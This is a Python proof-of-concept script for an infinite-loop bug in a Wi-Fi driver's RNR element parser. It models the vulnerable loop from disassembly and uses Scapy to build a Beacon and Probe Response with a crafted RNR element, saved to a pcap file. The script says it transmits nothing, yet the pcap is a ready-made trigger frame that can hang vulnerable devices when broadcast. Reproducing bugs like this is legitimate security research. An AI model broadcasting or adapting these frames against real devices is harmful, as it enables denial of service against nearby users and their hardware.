#!/usr/bin/env python3
"""
Safe, host-side reproduction/trigger generator for the target
scanParsingRnrElement (0x14381c) infinite-loop bug.

This script does NOT transmit anything. It:
  1. Re-implements the exact arithmetic of the vulnerable loop from the
     module disassembly and verifies that the crafted RNR IE never advances
     the 8-bit offset.
  2. Builds a minimal 802.11 Beacon and Probe Response containing the RNR IE
     C9 04 B0 15 00 00, and writes a monitor-mode pcap for a disposable
     test device + isolated RF setup.

Target path:
  nicRxProcessMgmtPacket 0x5b4f4
   -> scanProcessBeaconAndProbeResp 0x1463d8
   -> scanAddToBssDesc 0x143a68
   -> scanParsingRnrElement 0x14381c
"""
import sys

RNR_IE_HEX = "c904b0150000"  # EID 0xC9, len 4, body B0 15 00 00

def simulate_target_loop(ie: bytes, max_iters: int = 1_000_000):
    """Exact model of scanParsingRnrElement 0x143860-0x1438fc."""
    assert ie[0] == 0xC9
    ie_len = ie[1]
    body = ie[2:]
    if ie_len == 0:
        return {"exit": "zero_len", "iters": 0}

    w24 = 0  # 8-bit offset
    w28 = 0x1BE6
    iters = 0
    history = []

    while True:
        iters += 1
        if iters > max_iters:
            return {
                "exit": "nonterminating",
                "iters": iters,
                "offset": w24,
                "history_head": history[:8],
            }

        # 0x1438ac: ldrh w20, [x23, w24]
        w20 = int.from_bytes(body[w24:w24 + 2], "little")
        w22 = (w20 >> 8) & 0xFF  # TBTT info length
        history.append((w24, w20, w22))

        # 0x1438b8: accept 13..255 via 0x143904, or masked allowed lengths
        if w22 <= 0x0C:
            if ((1 << w22) & w28) == 0:
                return {"exit": "bad_tbtt_len", "iters": iters,
                        "offset": w24, "w22": w22}
        # 0x1438cc: opclass read; not needed for the arithmetic
        # 0x143890:
        count_plus_one = ((w20 >> 4) & 0xF) + 1
        w24 = (count_plus_one * w22 + w24 + 4) & 0xFF
        # 0x1438a4: cmp w24, IE_LEN, uxtb; b.hs exit
        if w24 >= ie_len:
            return {"exit": "offset_ge_ie_len", "iters": iters,
                    "offset": w24}

def main():
    ie = bytes.fromhex(RNR_IE_HEX)
    result = simulate_target_loop(ie)
    print("RNR IE:", ie.hex())
    print("Target loop simulation:", result)
    w20 = int.from_bytes(ie[2:4], "little")
    w22 = w20 >> 8
    count_plus_one = ((w20 >> 4) & 0xF) + 1
    print(f"w20=0x{w20:04x} TBTT_len={w22} count+1={count_plus_one}")
    print(f"next=(({count_plus_one}*{w22})+0+4)&0xff = "
          f"{((count_plus_one*w22)+4)&0xff}")
    assert result["exit"] == "nonterminating"

    # Build monitor-mode frames with Scapy (does not transmit).
    from scapy.all import Dot11, Dot11Beacon, Dot11Elt, RadioTap, wrpcap
    bssid = "02:11:22:33:44:55"
    ssid = "lab-rnr-control"
    rates = b"\x82\x84\x8b\x96\x0c\x12\x18\x24"

    common_ies = (
        Dot11Elt(ID=0, info=ssid.encode()) /
        Dot11Elt(ID=1, info=rates) /
        Dot11Elt(ID=201, info=ie[2:])
    )

    beacon = (
        RadioTap() /
        Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
              addr2=bssid, addr3=bssid) /
        Dot11Beacon(cap="ESS") /
        common_ies
    )
    probe_resp = (
        RadioTap() /
        Dot11(type=0, subtype=5, addr1="ff:ff:ff:ff:ff:ff",
              addr2=bssid, addr3=bssid) /
        Dot11Beacon(cap="ESS") /
        common_ies
    )
    out = "/tmp/rnr_trigger.pcap"
    wrpcap(out, [beacon, probe_resp])
    print("Wrote", out, "(no frames were transmitted)")
    print("Beacon length:", len(bytes(beacon)),
          "RNR IE tail:", bytes(beacon)[-len(ie):].hex())

if __name__ == "__main__":
    main()
